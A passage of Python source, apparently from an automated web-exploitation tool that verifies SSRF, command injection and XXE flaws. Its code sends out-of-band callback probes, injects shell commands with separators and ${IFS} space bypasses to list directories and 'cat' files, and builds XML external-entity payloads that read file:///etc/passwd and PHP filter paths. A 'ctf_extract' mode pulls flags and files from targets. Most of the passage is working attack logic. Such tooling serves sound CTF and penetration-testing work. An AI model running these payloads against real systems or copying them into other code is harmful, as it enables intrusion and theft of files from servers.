                        cand_paths.append(rel_prefix + target)
                    for cand in cand_paths:
                        follow_pl = cand if cand.startswith("php://") else (_LFI_FILTER_PREFIX + cand)
                        if follow_pl in seen_values or follow_pl in queued_values:
                            continue
                        queued_values.add(follow_pl)
                        queue.append((follow_pl, 1))
                        followups += 1
                        if followups >= 4:
                            break
                    if followups >= 4:
                        break

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind=attack, mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _verify_ssrf(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    listener = runtime.get("oob_listener")

    q_cands, b_cands = _candidate_params(task, "ssrf", rundir)
    params = q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands
    last_reason = "no_ssrf_confirmation"
    best_safe_finding = None

    if listener is not None:
        cb_host, cb_port = listener.endpoint_info()
        if (cb_host and cb_port) or (hasattr(listener, "is_available") and listener.is_available()):
            for param in params[:4]:
                tok_meta = listener.issue_token(str(task["task_id"]), kind="ssrf")
                cb_url = tok_meta["callback_url"]
                _safe_update_wm(
                    rundir, task,
                    {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": False, "hit_count": 0}]},
                )
                probe = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=cb_url, source="deep_verify:ssrf", phase="oob_probe",
                )
                if probe is None:
                    continue
                hits = listener.poll_hits(tok_meta["token"], task_id=str(task["task_id"]), wait_sec=0.5)
                if hits:
                    oob_ref = str(hits[0].get("evidence_ref") or "").strip()
                    if not oob_ref:
                        continue
                    _safe_update_wm(
                        rundir, task,
                        {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": True, "hit_count": len(hits)}]},
                    )
                    oob_obs = {
                        "hit": True,
                        "hit_count": len(hits),
                        "token": tok_meta["token"],
                        "task_id": str(task["task_id"]),
                        "evidence_ref": oob_ref,
                    }
                    rh_json = json.dumps({"status": probe["status"], "content_type": probe["content_type"]}, ensure_ascii=False)
                    finding, reason = _assess_and_commit(
                        task, runtime, attack="ssrf", mode=mode, endpoint=endpoint, method=method,
                        probe=probe, ev_refs=[oob_ref, probe["ref"]],
                        extra_ctx={"oob_observation": oob_obs}, resp_headers_json=rh_json,
                        title=f"SSRF 带外回调确认：{endpoint} 参数 {param}",
                        source_tag="ssrf_oob", param=param, attempts_out=attempts_out,
                    )
                    last_reason = reason or last_reason
                    if finding is not None:
                        if _is_goal_satisfied(finding, mode):
                            return finding
                        best_safe_finding = best_safe_finding or finding

    if mode == "ctf_extract":
        for param in params[:3]:
            for target_val in ("http://127.0.0.1/flag", "http://localhost/flag", "file:///flag"):
                probe = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=target_val, source="deep_verify:ssrf_ctf", phase="ctf_extract",
                )
                if probe is None:
                    continue
                finding, _ = _assess_and_commit(
                    task, runtime, attack="ssrf", mode=mode, endpoint=endpoint, method=method,
                    probe=probe, title=f"SSRF（CTF 提取）：{endpoint} 参数 {param}",
                    source_tag="ssrf_ctf", attempts_out=attempts_out,
                )
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="ssrf", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _send_raw_probe(
    req_fn, audit_fn, rundir, task, *,
    method: str, endpoint: str, data=None, headers=None, files=None,
    audit_body: str = "", source: str, phase: str,
):
    req_method = str(method or "POST").upper()
    t0 = time.monotonic()
    req_args = {"method": req_method, "url": endpoint}
    if headers:
        req_args["headers"] = dict(headers)
    if audit_body:
        req_args["body"] = audit_body
    if files is not None and isinstance(files, dict):
        req_args["files"] = sorted(str(k) for k in files.keys())
    kwargs = {"timeout": 10, "allow_redirects": False}
    if data is not None:
        kwargs["data"] = data
    if headers:
        kwargs["headers"] = dict(headers)
    if files is not None:
        kwargs["files"] = files
    try:
        resp = req_fn(req_method, endpoint, **kwargs)
    except Exception:                                             # noqa: BLE001
        return None
    if resp is None:
        return None
    elapsed_ms = round(max(0.0, (time.monotonic() - t0) * 1000.0), 2)
    body = getattr(resp, "text", None) or ""
    status = getattr(resp, "status_code", None)
    actor_id = getattr(resp, "identity_used", None) or "anonymous"
    hdrs = l2_primitives._lower_headers(getattr(resp, "headers", None))
    ctype = hdrs.get("content-type", "")
    ref, ln, lp = audit_fn(
        rundir, method=req_method, url=endpoint,
        request_body=audit_body, status=status, body=body,
        identity=actor_id, source=source, extra={"phase": phase},
    )
    return {
        "resp": resp,
        "status": status,
        "body": body,
        "content_type": ctype,
        "url": endpoint,
        "method": req_method,
        "param": "",
        "value": audit_body,
        "req_body": audit_body or None,
        "req_args_json": json.dumps(req_args, ensure_ascii=False),
        "req_args": req_args,
        "actor_id": actor_id,
        "elapsed_ms": elapsed_ms,
        "ref": ref or "",
        "line": ln,
        "log_path": lp or "",
    }


def _xxe_transports(task: dict) -> list[tuple[str, str | None]]:
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(
        task.get("request_contract"), dict) else {}
    ct = str(rc.get("content_type") or "").lower()
    file_fields = contracts.sanitize_param_names(rc.get("file_fields") or ())
    has_files = bool(file_fields) or rc.get("has_file_input") is True
    if "multipart" in ct or has_files:
        fields = file_fields or ["file"]
        return [("multipart", f) for f in fields[:2]]
    param_cands = list(dict.fromkeys([
        *contracts.sanitize_param_names(task.get("focus_params") or () if isinstance(task, dict) else ()),
        *contracts.sanitize_param_names(rc.get("body_params") or ()),
        *contracts.sanitize_param_names(task.get("need_params") or () if isinstance(task, dict) else ()),
        "xml",
    ]))[:2]
    if rc.get("json_like") is True or "json" in ct:
        return [*[("json", p) for p in param_cands], ("xml", None)][:3]
    if "form" in ct or "urlencoded" in ct:
        return [*[("form", p) for p in param_cands], ("xml", None)][:3]
    return [("xml", None), ("json", param_cands[0])]


def _send_xxe_probe(task: dict, runtime: dict, xml: str, transport: str, field, *, source: str, phase: str):
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "POST").upper()
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    rundir = runtime.get("rundir")
    if method in ("GET", "HEAD", "OPTIONS"):
        q_cands, _b = _candidate_params(task, "xxe", rundir)
        param = (q_cands or ["xml"])[0]
        return _send_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value=xml, source=source, phase=phase,
        )
    if transport == "multipart" and field:
        rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
        form_defaults = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
        file_fields = set(contracts.sanitize_param_names(rc.get("file_fields") or ()))
        body_params = contracts.sanitize_param_names(rc.get("body_params") or ())
        form_data = {}
        for p in body_params:
            if p == field or p in file_fields:
                continue
            form_data[p] = _sibling_default_value(p, form_defaults)
        files = {field: ("payload.xml", xml.encode("utf-8"), "application/xml")}
        audit_body = "multipart field=%s filename=payload.xml\n%s" % (field, xml)
        return _send_raw_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint,
            data=(form_data or None), headers={}, files=files,
            audit_body=audit_body, source=source, phase=phase,
        )
    if transport == "json" and field:
        json_raw = json.dumps({field: xml}, ensure_ascii=False)
        return _send_raw_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint,
            data=json_raw.encode("utf-8"),
            headers={"Content-Type": "application/json"},
            audit_body=json_raw, source=source, phase=phase,
        )
    if transport == "form" and field:
        form_raw = urllib.parse.urlencode({field: xml})
        return _send_raw_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint,
            data=form_raw.encode("utf-8"),
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            audit_body=form_raw, source=source, phase=phase,
        )
    return _send_raw_probe(
        req_fn, audit_fn, rundir, task,
        method=method, endpoint=endpoint,
        data=xml, headers={"Content-Type": "application/xml"},
        audit_body=xml, source=source, phase=phase,
    )


def _cmdi_filter_hint(probe: dict) -> bool:
    st = (probe or {}).get("status")
    if isinstance(st, int) and st in (403, 406, 429):
        return True
    return bool(_CMDI_FILTER_HINT_RE.search(str((probe or {}).get("body") or "")))


def _cmdi_target_paths(task: dict, rundir: str | None) -> list[str]:
    out, seen = [], set()

    def _add(raw) -> None:
        p = str(raw or "").strip().replace("\\", "/")
        if not p or len(p) > 80:
            return
        if not re.fullmatch(r"[A-Za-z0-9_./-]{1,80}", p) or p.startswith("-"):
            return
        if p not in seen:
            seen.add(p)
            out.append(p)

    if rundir:
        try:
            wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
            if isinstance(wm, dict):
                for p in (wm.get("known_paths") or ()):
                    _add(p)
        except Exception:                                         # noqa: BLE001
            pass
    for p in _same_origin_l0_script_targets(task, rundir):
        _add(p)
    return out[:6]


def _cmdi_parse_listing(body: str, *, limit: int = 3) -> list[str]:
    out, seen = [], set()
    for line in re.split(r"[\r\n]+", str(body or "")):
        for tok in re.split(r"\s+", line.strip()):
            t = tok.strip("[]*|,;:\"'<>()")
            if not t or t in (".", "..", "total") or t.startswith("-"):
                continue
            if not re.fullmatch(r"[A-Za-z0-9_.-]{1,40}", t) or t in seen:
                continue
            if re.search(r"\.[A-Za-z0-9]{1,8}\Z", t) or re.search(
                r"(?:flag|secret|key|token|pass|config|note|data|readme|source|app)", t, re.I,
            ):
                seen.add(t)
                out.append(t)
                if len(out) >= limit:
                    return out
    return out


def _verify_cmdi(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    q_cands, b_cands = _candidate_params(task, "cmdi", rundir)
    params = list(q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands)
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    prev_cv = _load_confirmed_vector(task, rundir, expected_attack="cmdi")
    confirmed_p = str(task.get("_confirmed_param") or prev_cv.get("param") or "").strip()
    if confirmed_p:
        if confirmed_p in params:
            params.remove(confirmed_p)
        params.insert(0, confirmed_p)
        if skip_safe:
            params = [confirmed_p]
    last_reason = "no_cmdi_echo"
    best_safe_finding = None

    for param in params[:4]:
        base = _send_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value="parallax_cmdi_safe", source="deep_verify:cmdi", phase="baseline",
        )
        if base is None:
            continue
        saw_filter_hint = _cmdi_filter_hint(base)
        working_sep = (
            task.get("_confirmed_sep")
            if isinstance(task.get("_confirmed_sep"), str) and task.get("_confirmed_sep")
            else prev_cv.get("separator")
        )
        working_space = prev_cv.get("space_bypass") if isinstance(prev_cv.get("space_bypass"), str) else None
        for sep, cmd in (() if skip_safe else _CMDI_SAFE_TEMPLATES):
            payload = sep + cmd
            inj = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=payload, source="deep_verify:cmdi", phase="safe_probe",
            )
            if inj is None:
                continue
            if _cmdi_filter_hint(inj):
                saw_filter_hint = True
            finding, reason = _assess_and_commit(
                task, runtime, attack="cmdi", assert_kind="cmdi", mode=mode,
                endpoint=endpoint, method=method, probe=inj,
                probes_for_attempts=(base, inj),
                ev_refs=[inj["ref"], base["ref"]],
                differential={
                    "marker": _CMDI_MARKER,
                    "raw_input": f"{inj['url']} {payload}",
                    "baseline": {"status": base["status"], "body": base["body"]},
                    "injected": {"status": inj["status"], "body": inj["body"]},
                    "control": {"status": base["status"], "body": base["body"]},
                },
                title=f"命令注入深度验证确认：{endpoint} 参数 {param}",
                source_tag="cmdi", param=param, attempts_out=attempts_out,
            )
            last_reason = reason or last_reason
            if finding is not None:
                working_sep = sep
                working_space = "${IFS}" if "${IFS}" in cmd else ("$IFS$9" if "$IFS$9" in cmd else " ")
                _record_confirmed_vector(rundir, task, {
                    "attack": "cmdi",
                    "param": str(param),
                    "separator": sep,
                    "space_bypass": working_space,
                    "payload_sample": payload,
                    "source_ref": str(inj.get("ref") or ""),
                })
                if _is_goal_satisfied(finding, mode):
                    return finding
                best_safe_finding = best_safe_finding or finding
                break

        if mode == "ctf_extract" and (best_safe_finding is not None or saw_filter_hint or skip_safe):
            seps = list(_CMDI_SEPARATORS)
            if isinstance(working_sep, str) and working_sep:
                if working_sep in seps:
                    seps.remove(working_sep)
                seps.insert(0, working_sep)
            base_spaces = [" ", "${IFS}", "$IFS$9"]
            if isinstance(working_space, str) and working_space:
                if working_space in base_spaces:
                    base_spaces.remove(working_space)
                base_spaces.insert(0, working_space)
            pref_sp = base_spaces[0]
            budget = [36]

            def _ext_send(value: str, phase: str):
                if budget[0] <= 0:
                    return None
                budget[0] -= 1
                return _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=value, source="deep_verify:cmdi_extract", phase=phase,
                )

            targets = _cmdi_target_paths(task, rundir)
            tried_targets = set()
            follow_index = 0
            if not targets:
                for listing_cmd in ("ls", f"ls{pref_sp}.."):
                    for sep in seps[:3]:
                        pr = _ext_send(sep + listing_cmd, "list_dir")
                        if pr is None:
                            continue
                        if _cmdi_filter_hint(pr):
                            continue
                        parsed = _cmdi_parse_listing(pr["body"], limit=3)
                        if parsed:
                            for item in parsed:
                                if item not in targets:
                                    targets.append(item)
                            break
                    if targets:
                        break

            while follow_index < len(targets) and budget[0] > 0 and len(tried_targets) < 8:
                target = targets[follow_index]
                follow_index += 1
                if target in tried_targets:
                    continue
                tried_targets.add(target)
                clue_paths = []
                for sep in seps:
                    spaces = list(base_spaces)
                    executed = False
                    for space in spaces:
                        if budget[0] <= 0:
                            break
                        payload = sep + "cat" + space + target
                        pr = _ext_send(payload, "read_target")
                        if pr is None:
                            continue
                        if _probe_has_ctf_flag(pr, runtime):
                            finding, _ = _assess_and_commit(
                                task, runtime, attack="cmdi", assert_kind="cmdi", mode=mode,
                                endpoint=endpoint, method=method, probe=pr,
                                title=f"命令注入（受控只读提取）：{endpoint} 参数 {param}",
                                source_tag="cmdi_extract", param=param, attempts_out=attempts_out,
                            )
                            if finding is not None:
                                if _is_goal_satisfied(finding, mode):
                                    return finding
                                best_safe_finding = best_safe_finding or finding
                                return best_safe_finding
                        if _cmdi_filter_hint(pr):
                            continue
                        st = pr.get("status")
                        if isinstance(st, int) and st >= 400:
                            continue
                        if pr.get("body"):
                            clue_paths = _update_wm_clues(
                                rundir, task, body_text=pr["body"], mode=mode,
                            )
                            executed = True
                            break
                    if executed:
                        break
                for p in (clue_paths or ())[:2]:
                    if isinstance(p, str) and p and p not in targets and len(targets) < 8:
                        targets.append(p)

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="cmdi", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


_XML_TAG_NAME_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_.-]{0,48}$")


def _xxe_payload(
    target: str,
    *,
    root_tag: str = "root",
    body_template: str = "<root>{entity_ref}</root>",
) -> str:
    safe_target = str(target or "").replace('"', "%22")
    rtag = root_tag if _XML_TAG_NAME_RE.fullmatch(str(root_tag or "")) else "root"
    tmpl = body_template if (isinstance(body_template, str) and "{entity_ref}" in body_template) else f"<{rtag}>{{entity_ref}}</{rtag}>"
    body_xml = tmpl.replace("{entity_ref}", "&xxe;")
    return (
        f'<?xml version="1.0"?><!DOCTYPE {rtag} ['
        f'<!ENTITY xxe SYSTEM "{safe_target}">'
        f']>{body_xml}'
    )


def _collect_xxe_candidate_skels(rundir: str | None, endpoint: str) -> list[tuple[str, str]]:
    default_skel = ("root", "<root>{entity_ref}</root>")
    if not rundir or not endpoint or not state.site_blackboard_enabled():
        return [default_skel]
    out: list[tuple[str, str]] = []
    seen: set[tuple[str, str]] = set()
    try:
        bb = state.get_origin_blackboard(rundir, endpoint)
        if not (isinstance(bb, dict) and bb.get("xml_skeletons")):
            bb = state.harvest_rundir_to_blackboard(rundir, endpoint)
        for item in (bb.get("xml_skeletons") or ()) if isinstance(bb, dict) else ():
            if not isinstance(item, dict):
                continue
            rtag = str(item.get("root") or "").strip()
            if not _XML_TAG_NAME_RE.fullmatch(rtag):
                continue
            for tmpl in (item.get("templates") or ()):
                if not isinstance(tmpl, str) or "{entity_ref}" not in tmpl:
                    continue
                pair = (rtag, tmpl)
                if pair not in seen:
                    seen.add(pair)
                    out.append(pair)
                    if len(out) >= 4:
                        break
            if len(out) >= 4:
                break
    except Exception:                                             # noqa: BLE001
        pass
    if default_skel not in seen:
        out.append(default_skel)
    return out


def _verify_xxe(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "POST").upper()
    rundir = runtime.get("rundir")
    listener = runtime.get("oob_listener")
    transports = _xxe_transports(task)
    last_reason = "no_xxe_parse"
    best_safe_finding = None
    candidate_skels = _collect_xxe_candidate_skels(rundir, endpoint)
    matched_skel: tuple[str, str] | None = None

    if listener is not None:
        cb_host, cb_port = listener.endpoint_info()
        if (cb_host and cb_port) or (hasattr(listener, "is_available") and listener.is_available()):
            tok_meta = listener.issue_token(str(task["task_id"]), kind="xxe")
            cb_url = tok_meta["callback_url"]
            _safe_update_wm(
                rundir, task,
                {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": False, "hit_count": 0}]},
            )
            oob_hit = False
            for r0, t0 in candidate_skels[:3]:
                xml = _xxe_payload(cb_url, root_tag=r0, body_template=t0)
                for transport, field in transports:
                    probe = _send_xxe_probe(
                        task, runtime, xml, transport, field, source="deep_verify:xxe", phase="oob_probe",
                    )
                    if probe is None:
                        continue
                    hits = listener.poll_hits(tok_meta["token"], task_id=str(task["task_id"]), wait_sec=0.5)
                    if not hits:
                        continue
                    oob_ref = str(hits[0].get("evidence_ref") or "").strip()
                    if not oob_ref:
                        continue
                    matched_skel = (r0, t0)
                    _safe_update_wm(
                        rundir, task,
                        {"oob_tokens": [{"token": tok_meta["token"], "callback_url": cb_url, "hit": True, "hit_count": len(hits)}]},
                    )
                    oob_obs = {
                        "hit": True,
                        "hit_count": len(hits),
                        "token": tok_meta["token"],
                        "task_id": str(task["task_id"]),
                        "evidence_ref": oob_ref,
                    }
                    rh_json = json.dumps(
                        {"status": probe["status"], "content_type": probe["content_type"]},
                        ensure_ascii=False,
                    )
                    finding, reason = _assess_and_commit(
                        task, runtime, attack="xxe", assert_kind="ssrf", mode=mode,
                        endpoint=endpoint, method=method, probe=probe,
                        ev_refs=[oob_ref, probe["ref"]],
                        extra_ctx={"oob_observation": oob_obs}, resp_headers_json=rh_json,
                        title=f"XXE 带外实体回调确认：{endpoint}",
                        source_tag="xxe_oob", attempts_out=attempts_out,
                    )
                    last_reason = reason or last_reason
                    if finding is not None:
                        if _is_goal_satisfied(finding, mode):
                            return finding
                        best_safe_finding = best_safe_finding or finding
                    oob_hit = True
                    break
                if oob_hit:
                    break

    for skel_rtag, skel_tmpl in candidate_skels[:5]:
        internal_body = skel_tmpl.replace("{entity_ref}", "&parallax;")
        internal_xml = (
            f'<?xml version="1.0"?><!DOCTYPE {skel_rtag} ['
            f'<!ENTITY parallax "{_XXE_INTERNAL_MARKER}">'
            f']>{internal_body}'
        )
        hit_internal = False
        for transport, field in transports:
            probe = _send_xxe_probe(
                task, runtime, internal_xml, transport, field,
                source="deep_verify:xxe", phase="internal_entity",
            )
            if probe is None:
                continue
            body = str(probe.get("body") or "")
            st = probe.get("status")
            if isinstance(st, int) and not (200 <= st < 300):
                continue
            if _XXE_INTERNAL_MARKER in body and "<!ENTITY" not in body and "<!DOCTYPE" not in body:
                matched_skel = (skel_rtag, skel_tmpl)
                finding, reason = _assess_and_commit(
                    task, runtime, attack="xxe", assert_kind="xxe", mode=mode,
                    endpoint=endpoint, method=method, probe=probe,
                    extra_ctx={"xxe_internal_entity": {"marker": _XXE_INTERNAL_MARKER}},
                    title=f"XXE 无害内部实体展开确认：{endpoint}",
                    source_tag="xxe_internal", attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                hit_internal = True
                break
        if hit_internal:
            break

    if mode == "ctf_extract":
        targets, seen_targets = [], set()

        def _add_target(raw) -> None:
            t = str(raw or "").strip()
            if t and t not in seen_targets:
                seen_targets.add(t)
                targets.append(t)

        def _target_variants(raw_path) -> list[str]:
            p = str(raw_path or "").strip()
            if not p or len(p) > 160:
                return []
            if p.startswith(("php://", "file://")):
                return [p]
            out = [_LFI_FILTER_PREFIX + p, p]
            if p.startswith("/"):
                out.append("file://" + p)
            return out

        for script in _same_origin_l0_script_targets(task, rundir):
            for cand in _target_variants(script):
                _add_target(cand)
        if rundir:
            try:
                wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
                if isinstance(wm, dict):
                    for p in (wm.get("known_paths") or ()):
                        if not isinstance(p, str) or not p.strip():
                            continue
                        for cand in _target_variants(p.strip()):
                            _add_target(cand)
            except Exception:                                     # noqa: BLE001
                pass
        _add_target("file:///etc/passwd")
        initial_targets = targets[:10]
        seen_targets = set(initial_targets)
        queue: list[tuple[str, int]] = [(t, 0) for t in initial_targets]
        extract_skels = [matched_skel] if matched_skel is not None else candidate_skels[:4]
        followups = 0
        while queue:
            target, depth = queue.pop(0)
            clue_paths: list[str] = []
            templates: list[str] = []
            for skel_rtag, skel_tmpl in extract_skels:
                pl_xml = _xxe_payload(target, root_tag=skel_rtag, body_template=skel_tmpl)
                if pl_xml not in templates:
                    templates.append(pl_xml)
            for xml in templates:
                for transport, field in transports:
                    probe = _send_xxe_probe(
                        task, runtime, xml, transport, field,
                        source="deep_verify:xxe_ctf", phase="ctf_extract",
                    )
                    if probe is None:
                        continue
                    decoded_chunks = (
                        _decode_b64_printable_chunks(probe["body"])
                        if "base64-encode" in target else []
                    )
                    eval_body = (
                        (probe["body"] + "\n[base64_decoded]\n" + "\n".join(decoded_chunks))[:4096]
                        if decoded_chunks else probe["body"]
                    )
                    for p in _update_wm_clues(rundir, task, body_text=probe["body"], mode=mode) or ():
                        if isinstance(p, str) and p and p not in clue_paths:
                            clue_paths.append(p)
                    finding, reason = _assess_and_commit(
                        task, runtime, attack="xxe", assert_kind="xxe", mode=mode,
                        endpoint=endpoint, method=method, probe=probe,
                        eval_body=eval_body,
                        commit_body=(eval_body if decoded_chunks else None),
                        title=f"XXE 受控文件读取确认：{endpoint}",
                        source_tag="xxe_ctf", attempts_out=attempts_out,
                    )
                    last_reason = reason or last_reason
                    if finding is not None:
                        if _is_goal_satisfied(finding, mode):
                            return finding
                        best_safe_finding = best_safe_finding or finding
            if depth == 0 and followups < 3:
                for path in clue_paths:
                    if followups >= 3:
                        break
                    queued = False
                    for cand in _target_variants(path):
                        if cand in seen_targets:
                            continue
                        if len(seen_targets) >= 18:
                            break
                        seen_targets.add(cand)
                        queue.append((cand, 1))
                        queued = True
                    if queued:
                        followups += 1

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="xxe", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


_DEEP_HANDLERS = {
    "sqli": _verify_sqli,
    "ssti": _verify_ssti,
    "lfi": _verify_lfi,
    "path_traversal": _verify_lfi,
    "ssrf": _verify_ssrf,
    "cmdi": _verify_cmdi,
    "xxe": _verify_xxe,
}


def run_deep_verify(
    task: dict,
    attempts: list[dict],
    runtime: dict,
    *,
    attempts_out: list[dict] | None = None,
) -> dict | None:
    """按 task['attack'] 与 resolve_verify_mode(runtime.get('profile')) 分发深层验证子流程。"""
    if not deep_verify_enabled():
        return None
    if not isinstance(task, dict) or not isinstance(runtime, dict):
        return None
    attack = str(task.get("attack") or "").strip().lower()
    if attack in authz_queue.A_TIER_ATTACKS:
        return None
    if not task.get("task_id") or not task.get("endpoint"):
        return None
    for req_key in ("request_fn", "audit_fn", "harness_attempt_fn", "attach_audit_fn"):
        if not callable(runtime.get(req_key)):
            return None

    mode = resolve_verify_mode(runtime.get("profile"))
    rundir = runtime.get("rundir")
    allowed, gate_reason = write_probe_allowed(task, mode, allow_probe=runtime.get("allow_state_probe"))
    if not allowed:
        _record_dv_history(rundir, task, kind=attack, mode=mode, outcome="blocked", reason=gate_reason)
        return None

    handler = _DEEP_HANDLERS.get(attack)
    if handler is None:
        return None

    esc_round = 0
    try:
        esc_round = int(task.get("escalation_round") or 0)
    except (TypeError, ValueError):
        esc_round = 0
    if (
        mode == "ctf_extract"
        and rundir
        and esc_round >= 1
        and os.environ.get("FX_DV_DEDUP_ESC", "1").strip() != "0"
    ):
        rid = state.root_task_id_of(task)
        if rid:
            try:
                wm_prev = state.get_task_working_memory(rundir, rid)
            except Exception:                                     # noqa: BLE001
                wm_prev = None
            if isinstance(wm_prev, dict):
                cur_sig = _wm_clues_signature(rundir, task)
                hist = wm_prev.get("deep_verify_history")
                if isinstance(hist, list) and any(
                    isinstance(h, dict)
                    and h.get("kind") == attack
                    and h.get("mode") == "ctf_extract"
                    and h.get("clues_sig") == cur_sig
                    and h.get("outcome") in ("confirmed", "not_confirmed")
                    for h in hist
                ):
                    return None

    try:
        res = handler(task, runtime, mode, attempts_out=attempts_out)
        if res is not None and mode == "ctf_extract" and not res.get("ctf_flag_matched"):
            _record_dv_history(
                rundir, task, kind=attack, mode=mode,
                outcome="not_confirmed", reason="safe_t3_without_flag",
            )
        return res
    except Exception as exc:                                      # noqa: BLE001
        _record_dv_history(
            rundir, task, kind=attack, mode=mode, outcome="error",
            reason=f"{type(exc).__name__}:{auth.redact(str(exc))[:120]}",
        )
        return None
